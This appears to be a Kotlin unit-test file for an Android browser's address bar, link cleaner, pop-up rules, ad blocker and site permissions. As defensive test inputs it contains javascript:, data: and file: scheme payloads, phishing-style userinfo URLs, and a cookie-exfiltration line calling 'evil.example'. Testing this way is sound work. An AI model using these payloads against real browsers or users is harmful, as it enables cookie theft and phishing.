package com.example.liquidsurf.hostile

import com.example.liquidsurf.web.AdBlock
import com.example.liquidsurf.web.CustomSearchIndex
import com.example.liquidsurf.web.LinkCleaner
import com.example.liquidsurf.web.PopupRules
import com.example.liquidsurf.web.SearchEngines
import com.example.liquidsurf.web.SiteNames
import com.example.liquidsurf.web.SitePrefs
import com.example.liquidsurf.web.WebPrefs
import com.example.liquidsurf.web.currentSearchEngine
import com.example.liquidsurf.web.displayHost
import com.example.liquidsurf.web.normalizeToUrl
import com.example.liquidsurf.web.parseCssColor
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.RuntimeEnvironment

/** What the address bar makes of typed or pasted text (search vs address), and the address label. */
@RunWith(RobolectricTestRunner::class)
class AddressBarHostileTest {
    @Before fun setUp() { WebPrefs.searchEngineIndex = 0; WebPrefs.customSearch = "" }
    @After fun tearDown() { WebPrefs.searchEngineIndex = 0; WebPrefs.customSearch = "" }

    private fun isSearch(s: String) = s.startsWith("https://www.google.com/search?q=")

    @Test fun addresses() {
        assertEquals("https://example.com", normalizeToUrl("example.com"))
        assertEquals("https://example.com/a?b=c", normalizeToUrl("  example.com/a?b=c  "))
        assertEquals("https://sub.example.co.uk", normalizeToUrl("sub.example.co.uk"))
        assertEquals("https://Example.COM", normalizeToUrl("HTTPS://Example.COM"))
        assertEquals("http://x.com", normalizeToUrl("HtTp://x.com"))
        assertEquals("about:blank", normalizeToUrl("ABOUT:blank"))
        assertEquals("https://xn--bcher-kva.de", normalizeToUrl("xn--bcher-kva.de"))
        assertEquals("https://bücher.de", normalizeToUrl("bücher.de"))
    }

    @Test fun localAddressesUseHttp() {
        assertEquals("http://localhost", normalizeToUrl("localhost"))
        assertEquals("http://LOCALHOST:3000/x", normalizeToUrl("LOCALHOST:3000/x"))
        assertEquals("http://192.168.1.1", normalizeToUrl("192.168.1.1"))
        assertEquals("http://10.0.0.2:8080/admin", normalizeToUrl("10.0.0.2:8080/admin"))
    }

    @Test fun searches() {
        listOf("hello world", "pi", "3.14", "1.5.10", "what is example.com", "C++", "e-mail", "#hashtag", "@user", "?", "...",
            ".hidden", "trailing.", "çok güzel", "日本語", "\"quoted.phrase\" here").forEach { assertTrue(it, isSearch(normalizeToUrl(it))) }
    }

    @Test fun emptyStaysEmpty() { assertEquals("", normalizeToUrl("   ")) }

    @Test fun searchWordsAreEncoded() {
        val s = normalizeToUrl("a&b=c #d %e +f/g")
        assertTrue(s, s.endsWith("a%26b%3Dc%20%23d%20%25e%20%2Bf%2Fg"))
    }

    @Test fun dangerousSchemesNeverLoadAsThemselves() {
        // Typed or pasted, these must become a search or a harmless https:// address, never run.
        listOf(
            "javascript:alert(1)", "javascript:alert(document.cookie)", "JaVaScRiPt:alert(1)", " javascript:alert(1)",
            "data:text/html,<script>alert(1)</script>", "data:text/html;base64,PHNjcmlwdD4=", "file:///sdcard/Download/x.html",
            "file:///data/data/io.github.enesgithub.liquidsurf/shared_prefs/liquidsurf.xml", "content://media/external/file/1",
            "intent://scan/#Intent;scheme=zxing;package=com.x;end", "vbscript:msgbox(1)", "view-source:https://a.com",
            "chrome://settings", "blob:https://a.com/uuid", "jar:file:///x!/y", "\u0000javascript:alert(1)", "java\tscript:alert(1)",
        ).forEach { raw ->
            val out = normalizeToUrl(raw)
            assertTrue("$raw -> $out", out.isEmpty() || out.startsWith("https://") || out.startsWith("http://"))
        }
    }

    @Test fun customSearchEngine() {
        WebPrefs.searchEngineIndex = CustomSearchIndex
        WebPrefs.customSearch = "  https://s.example/find?x=%s&lang=tr  "
        assertEquals("https://s.example/find?x=two%20words&lang=tr", normalizeToUrl("two words"))
        WebPrefs.customSearch = "https://s.example/?q="
        assertEquals("https://s.example/?q=x%20y", normalizeToUrl("x y"))
        WebPrefs.customSearch = "   "
        assertEquals("Google", currentSearchEngine().name)
    }

    @Test fun outOfRangeEngineFallsBackToGoogle() {
        WebPrefs.searchEngineIndex = 99
        assertEquals("Google", currentSearchEngine().name)
        WebPrefs.searchEngineIndex = -1
        assertEquals("Google", currentSearchEngine().name)
        assertEquals(4, SearchEngines.size)
    }

    @Test fun bug_customSearchMustBeAWebAddress() {
        WebPrefs.searchEngineIndex = CustomSearchIndex
        WebPrefs.customSearch = "javascript:fetch('https://evil.example/?'+document.cookie)//%s"
        val out = normalizeToUrl("my bank")
        assertTrue(out, out.startsWith("https://") || out.startsWith("http://"))
    }

    @Test fun bug_mailtoIsNotTurnedIntoAWebAddress() {
        assertFalse(normalizeToUrl("mailto:someone@example.com").startsWith("https://mailto"))
    }

    @Test fun bug_ipv6LiteralIsAnAddress() {
        assertEquals("http://[::1]:8080", normalizeToUrl("[::1]:8080"))
    }

    @Test fun displayHostLabel() {
        assertEquals("example.com", displayHost("https://www.example.com/path?q=1"))
        assertEquals("", displayHost("   "))
        assertEquals("not a url", displayHost("not a url"))
        assertEquals("sub.example.com", displayHost("https://sub.example.com"))
        assertEquals("evil.com", displayHost("https://paypal.com@evil.com/login"))
    }

    @Test fun displayHostShowsRealHostNotUserinfoOrTricks() {
        assertEquals("evil.com", displayHost("https://www.paypal.com:secure@evil.com/"))
        assertEquals("paypal.com.evil.com", displayHost("https://www.paypal.com.evil.com/"))
    }

    @Test fun cssColors() {
        assertEquals(0xFFFF0000.toInt(), parseCssColor("\"#ff0000\""))
        assertEquals(0xFFAABBCC.toInt(), parseCssColor("#abc"))
        assertEquals(0xFF0A141E.toInt(), parseCssColor("rgb(10, 20, 30)"))
        assertEquals(0xFFFF0000.toInt(), parseCssColor("rgba(300, -5, 0, 0.5)"))
        assertEquals(0xFF0A141E.toInt(), parseCssColor("rgb(10.7, 20.2, 30.9)"))
        listOf(null, "", "  ", "null", "\"null\"", "#ab", "#gggggg", "rgb(1,2)", "rgb(a,b,c)", "red", "hsl(0,0%,0%)", "transparent", "#").forEach {
            assertNull(it.toString(), parseCssColor(it))
        }
    }

    @Test fun bug_transparentThemeColorIsNoColor() {
        assertNull(parseCssColor("rgba(0, 0, 0, 0)"))
    }

    @Test fun cssColorEightDigitHexUsesTheFirstSix() {
        assertEquals(0xFF112233.toInt(), parseCssColor("#11223344"))
    }

    @Test fun cssColorModernSpaceSyntax() {
        // "rgb(10 20 30)" (CSS Color 4) is what getComputedStyle may give for some values: no crash either way.
        parseCssColor("rgb(10 20 30)")
    }
}

/** Removing tracking parameters from links. */
class LinkCleanerHostileTest {
    @Test fun removesKnownTrackers() {
        assertEquals("https://a.com/?keep=1", LinkCleaner.clean("https://a.com/?UTM_SOURCE=x&keep=1&FbClId=2&_ga=3"))
        assertEquals("https://a.com/", LinkCleaner.clean("https://a.com/?gclid=1&msclkid=2&utm_=3"))
        assertEquals("https://a.com/p#frag?utm_source=x", LinkCleaner.clean("https://a.com/p?fbclid=1#frag?utm_source=x"))
    }

    @Test fun leavesOtherSchemesAndCleanLinksAlone() {
        listOf("http://a.com", "https://a.com/?", "https://a.com/?#x", "ftp://a.com/?utm_source=1", "javascript:x?utm_source=1",
            "HTTPS://A.COM/?utm_source=1", "https://a.com/?utmsource=1", "https://a.com/?sutm_source=1").forEach {
            assertEquals(it, LinkCleaner.clean(it))
        }
    }

    @Test fun keepsValuesWithEqualsAndEncodedAmpersands() {
        assertEquals("https://a.com/?u=https%3A%2F%2Fb.com%3Fx%3D1%26y%3D2", LinkCleaner.clean("https://a.com/?u=https%3A%2F%2Fb.com%3Fx%3D1%26y%3D2&utm_medium=e"))
        assertEquals("https://a.com/?a==b", LinkCleaner.clean("https://a.com/?a==b&gclid=z"))
    }

    @Test fun emptyPartsGoWhenATrackerIsRemoved() {
        assertEquals("https://a.com/?a=1&b=2", LinkCleaner.clean("https://a.com/?a=1&&b=2&fbclid=x"))
    }

    @Test fun bug_linkWithoutTrackersIsReturnedUnchanged() {
        assertEquals("https://a.com/?a=1&&b=2", LinkCleaner.clean("https://a.com/?a=1&&b=2"))
        assertEquals("https://a.com/?a=1&", LinkCleaner.clean("https://a.com/?a=1&"))
    }

    @Test fun parameterWithoutValue() {
        assertEquals("https://a.com/?x", LinkCleaner.clean("https://a.com/?x&fbclid"))
    }

    @Test fun hugeQuery() {
        val q = (1..5000).joinToString("&") { "p$it=v" }
        assertEquals("https://a.com/?$q", LinkCleaner.clean("https://a.com/?$q&utm_source=1"))
    }

    @Test fun cleanIfEnabledFollowsTheSetting() {
        val before = WebPrefs.stripTracking
        try {
            WebPrefs.stripTracking = false
            assertEquals("https://a.com/?fbclid=1", LinkCleaner.cleanIfEnabled("https://a.com/?fbclid=1"))
            WebPrefs.stripTracking = true
            assertEquals("https://a.com/", LinkCleaner.cleanIfEnabled("https://a.com/?fbclid=1"))
        } finally { WebPrefs.stripTracking = before }
    }

    @Test fun bug_questionMarkInsideTheFragmentIsNotTheQuery() {
        assertEquals("https://a.com/#/route?utm_source=1&id=2", LinkCleaner.clean("https://a.com/#/route?utm_source=1&id=2"))
    }
}

/** Grouping hosts into sites, readable names, and junk pages. */
class SiteNamesHostileTest {
    @Test fun sites() {
        assertEquals("wikipedia.org", SiteNames.site("en.m.wikipedia.org"))
        assertEquals("bbc.co.uk", SiteNames.site("www.bbc.co.uk"))
        assertEquals("hurriyet.com.tr", SiteNames.site("WWW.HURRIYET.COM.TR"))
        assertEquals("maps.google.com", SiteNames.site("maps.google.com"))
        assertEquals("example.com", SiteNames.site("example.com"))
        assertEquals("localhost", SiteNames.site("localhost"))
        assertEquals("", SiteNames.site(""))
        assertEquals("::1", SiteNames.site("::1"))
        assertEquals("1.2.3.4", SiteNames.site("1.2.3.4"))
    }

    @Test fun names() {
        assertEquals("Wikipedia", SiteNames.name("en.wikipedia.org"))
        assertEquals("Maps", SiteNames.name("maps.google.com"))
        assertEquals("Bbc", SiteNames.name("bbc.co.uk"))
        assertEquals("", SiteNames.name(""))
        assertEquals("Istanbul", SiteNames.name("istanbul.gov.tr"))
        assertEquals("Ünlü", SiteNames.name("ünlü.com.tr"))
    }

    @Test fun bug_publicSuffixesAreNotSites() {
        assertEquals("ox.ac.uk", SiteNames.site("www.ox.ac.uk"))
        assertEquals("alice.github.io", SiteNames.site("alice.github.io"))
    }

    @Test fun junk() {
        assertTrue(SiteNames.isJunk("https://consent.youtube.com/m?x"))
        assertTrue(SiteNames.isJunk("https://guce.yahoo.com/consent"))
        assertTrue(SiteNames.isJunk("https://www.google.com/sorry/index?continue=x"))
        assertFalse(SiteNames.isJunk("https://consentmanager.net/"))
        assertFalse(SiteNames.isJunk("https://example.com/consent.html"))
        assertFalse(SiteNames.isJunk("not a url"))
        assertFalse(SiteNames.isJunk(""))
    }
}

/** Which new windows count as sign-in or same-site (the pop-up blocker's allow list). */
class PopupRulesHostileTest {
    @Test fun sameSite() {
        assertTrue(PopupRules.sameSite("a.example.com", "b.example.com"))
        assertTrue(PopupRules.sameSite("WWW.Example.co.uk", "shop.example.co.uk"))
        assertFalse(PopupRules.sameSite("example.com", null))
        assertFalse(PopupRules.sameSite("evil-example.com", "example.com"))
        assertFalse(PopupRules.sameSite("example.com.evil.com", "example.com"))
        assertFalse(PopupRules.sameSite("example.co.uk", "other.co.uk"))
    }

    @Test fun knownSignInSites() {
        assertTrue(PopupRules.isSignIn("https://accounts.google.com/o/oauth2/auth?client_id=1"))
        assertTrue(PopupRules.isSignIn("https://github.com/login"))
        assertTrue(PopupRules.isSignIn("https://appleid.apple.com:443/auth"))
    }

    @Test fun lookAlikePrefixesNeedSignInQuestions() {
        assertFalse(PopupRules.isSignIn("https://login.ads.example/landing"))
        assertTrue(PopupRules.isSignIn("https://login.example.com/oauth2/authorize?client_id=x"))
        assertTrue(PopupRules.isSignIn("https://auth.example.com/?response_type=code"))
        assertFalse(PopupRules.isSignIn("https://evil.com/?client_id=x"))
        assertFalse(PopupRules.isSignIn("https://accounts.evil.com/promo"))
        assertFalse(PopupRules.isSignIn("not a url"))
        assertFalse(PopupRules.isSignIn(""))
    }

    @Test fun bug_userInfoDoesNotMakeASignInWindow() {
        assertFalse(PopupRules.isSignIn("https://github.com:x@ads.example/"))
        assertFalse(PopupRules.isSignIn("https://accounts.google.com@ads.example/"))
        assertFalse(PopupRules.isSignIn("https://accounts.google.com@ads.example/oauth2/x?client_id=1"))
    }
}

/** The ad and tracker host list. */
@RunWith(RobolectricTestRunner::class)
class AdBlockHostileTest {
    @Suppress("UNCHECKED_CAST")
    private val hosts get() = Peek.field(AdBlock, "hosts") as MutableSet<String>

    @Before fun setUp() { AdBlock.init(RuntimeEnvironment.getApplication()) }

    @Test fun builtInHostsAndSubdomainsAreBlocked() {
        assertTrue(AdBlock.shouldBlock("doubleclick.net"))
        assertTrue(AdBlock.shouldBlock("stats.g.DOUBLECLICK.net"))
        assertTrue(AdBlock.isListed("a.b.c.taboola.com"))
        assertFalse(AdBlock.shouldBlock("example.com"))
        assertFalse(AdBlock.shouldBlock(null)); assertFalse(AdBlock.shouldBlock(""))
        assertFalse(AdBlock.isListed(null))
    }

    @Test fun lookAlikesOfBlockedHostsAreNotBlocked() {
        assertFalse(AdBlock.shouldBlock("notdoubleclick.net"))
        assertFalse(AdBlock.shouldBlock("doubleclick.net.example.com"))
        assertFalse(AdBlock.isListed("media.network"))
    }

    @Test fun bareTldIsNeverTested() {
        hosts.add("net")
        try { assertFalse(AdBlock.shouldBlock("example.net")) } finally { hosts.remove("net") }
    }

    @Test fun countGoesUpOnlyWhenBlocking() {
        val before = AdBlock.blockedCount
        AdBlock.isListed("doubleclick.net"); AdBlock.shouldBlock("example.org")
        assertEquals(before, AdBlock.blockedCount)
        AdBlock.shouldBlock("doubleclick.net")
        assertEquals(before + 1, AdBlock.blockedCount)
    }

    @Test fun bug_trailingDotHostIsBlocked() {
        assertTrue(AdBlock.shouldBlock("doubleclick.net."))
    }

    @Test fun enabledForFollowsTheGlobalAndSiteSwitch() {
        val p = RuntimeEnvironment.getApplication().getSharedPreferences("adblock-test", 0)
        p.edit().clear().commit()
        SitePrefs.init(p)
        val before = WebPrefs.adBlock
        try {
            WebPrefs.adBlock = true
            assertTrue(AdBlock.enabledFor("news.com")); assertTrue(AdBlock.enabledFor(null))
            SitePrefs.set("www.news.com", SitePrefs.ADS, SitePrefs.OFF)
            assertFalse(AdBlock.enabledFor("news.com"))
            WebPrefs.adBlock = false
            assertFalse(AdBlock.enabledFor("other.com"))
        } finally { WebPrefs.adBlock = before; SitePrefs.resetAll() }
    }

    @Test fun blockedResponseIsFreshEachTime() {
        val a = AdBlock.blockedResponse(); val b = AdBlock.blockedResponse()
        assertTrue(a.data !== b.data)
        assertEquals(-1, a.data.read())
    }

    @Test fun updateWithNothingFetchedKeepsTheList() {
        FakeNet.install()
        FakeNet.route = { null }
        try { assertEquals(-1, AdBlock.update(RuntimeEnvironment.getApplication())) } finally { FakeNet.reset() }
    }

    @Test fun updateParsesHostsFiles() {
        FakeNet.install()
        val body = buildString {
            append("# comment\n127.0.0.1 localhost\n0.0.0.0 0.0.0.0\n0.0.0.0 a b\n0.0.0.0\ttabbed.example\n")
            repeat(1200) { append("0.0.0.0 ads$it.Example.COM # trailing\n") }
        }
        FakeNet.route = { FakeNet.Response(200, body) }
        try {
            val n = AdBlock.update(RuntimeEnvironment.getApplication())
            assertTrue(n >= 1200)
            assertTrue(AdBlock.isListed("x.ads7.example.com"))
            assertFalse(AdBlock.isListed("localhost"))
        } finally { FakeNet.reset() }
    }
}

/** Per-site decisions (camera, mic, location, JS, desktop, ads, cookies, zoom). */
@RunWith(RobolectricTestRunner::class)
class SitePrefsHostileTest {
    private val prefs get() = RuntimeEnvironment.getApplication().getSharedPreferences("siteprefs-test", 0)

    @Before fun setUp() { prefs.edit().clear().commit(); SitePrefs.init(prefs); SitePrefs.defaults.fill(0) }

    @Test fun setGetAndWwwSharing() {
        SitePrefs.set("WWW.Example.com", SitePrefs.CAMERA, SitePrefs.ALLOW)
        assertEquals(SitePrefs.ALLOW, SitePrefs.get("example.com", SitePrefs.CAMERA))
        assertEquals(SitePrefs.ASK, SitePrefs.get("sub.example.com", SitePrefs.CAMERA))
        assertEquals(listOf("example.com"), SitePrefs.savedHosts())
    }

    @Test fun blankHostIsIgnoredAndUnknownKindAsks() {
        SitePrefs.set("  ", SitePrefs.CAMERA, SitePrefs.ALLOW)
        assertTrue(SitePrefs.savedHosts().isEmpty())
        assertEquals(SitePrefs.ASK, SitePrefs.get("a.com", 99))
        assertEquals(SitePrefs.ASK, SitePrefs.get("a.com", -1))
    }

    @Test fun backToAskRemovesTheSite() {
        SitePrefs.set("a.com", SitePrefs.MIC, SitePrefs.BLOCK)
        SitePrefs.set("a.com", SitePrefs.MIC, SitePrefs.ASK)
        assertTrue(SitePrefs.savedHosts().isEmpty())
    }

    @Test fun defaultsApplyOnlyToUndecidedSites() {
        SitePrefs.setDefault(SitePrefs.LOCATION, SitePrefs.BLOCK)
        assertEquals(SitePrefs.BLOCK, SitePrefs.effective("a.com", SitePrefs.LOCATION))
        SitePrefs.set("a.com", SitePrefs.LOCATION, SitePrefs.ALLOW)
        assertEquals(SitePrefs.ALLOW, SitePrefs.effective("a.com", SitePrefs.LOCATION))
    }

    @Test fun persistedAndReadBack() {
        SitePrefs.set("a.com", SitePrefs.ZOOM, 150)
        SitePrefs.setDefault(SitePrefs.CAMERA, SitePrefs.BLOCK)
        SitePrefs.defaults.fill(0)
        SitePrefs.init(prefs)
        assertEquals(150, SitePrefs.get("a.com", SitePrefs.ZOOM))
        assertEquals(SitePrefs.BLOCK, SitePrefs.defaults[SitePrefs.CAMERA])
    }

    @Test fun shortArraysFromOlderVersionsAreReadAsAsk() {
        prefs.edit().putString("site_perms", """{"a.com":[1,2]}""").commit()
        SitePrefs.init(prefs)
        assertEquals(SitePrefs.ALLOW, SitePrefs.get("a.com", SitePrefs.CAMERA))
        assertEquals(SitePrefs.ASK, SitePrefs.get("a.com", SitePrefs.ZOOM))
    }

    @Test fun corruptStoredDataIsIgnored() {
        prefs.edit().putString("site_perms", "{oops").putString("site_defaults", "x,y,2,9,9").commit()
        SitePrefs.init(prefs)
        assertTrue(SitePrefs.savedHosts().isEmpty())
        assertEquals(listOf(0, 0, 2), SitePrefs.defaults.toList())
    }

    @Test fun resetOneAndAll() {
        SitePrefs.set("a.com", SitePrefs.JS, SitePrefs.OFF); SitePrefs.set("b.com", SitePrefs.JS, SitePrefs.OFF)
        SitePrefs.reset("www.a.com")
        assertEquals(listOf("b.com"), SitePrefs.savedHosts())
        SitePrefs.resetAll()
        assertTrue(SitePrefs.savedHosts().isEmpty())
    }

    @Test fun bug_effectiveForANonPermissionKindDoesNotCrash() {
        assertEquals(SitePrefs.ASK, SitePrefs.effective("a.com", SitePrefs.JS))
    }

    @Test fun bug_setWithAnUnknownKindDoesNotCrash() {
        SitePrefs.set("a.com", 8, SitePrefs.ON)
    }

    @Test fun bug_missingDefaultsGoBackToAsk() {
        SitePrefs.setDefault(SitePrefs.CAMERA, SitePrefs.BLOCK)
        prefs.edit().remove("site_defaults").commit()
        SitePrefs.init(prefs)
        assertEquals(SitePrefs.ASK, SitePrefs.defaults[SitePrefs.CAMERA])
    }

    @Test fun clearMarkedSitesOnlyTouchesMarked() {
        SitePrefs.set("a.com", SitePrefs.COOKIES, SitePrefs.ON)
        SitePrefs.set("b.com", SitePrefs.JS, SitePrefs.OFF)
        com.example.liquidsurf.web.CookieUtil.clearMarkedSites()     // no WebView here: must not throw
        com.example.liquidsurf.web.CookieUtil.clearFor("a.com")
    }
}
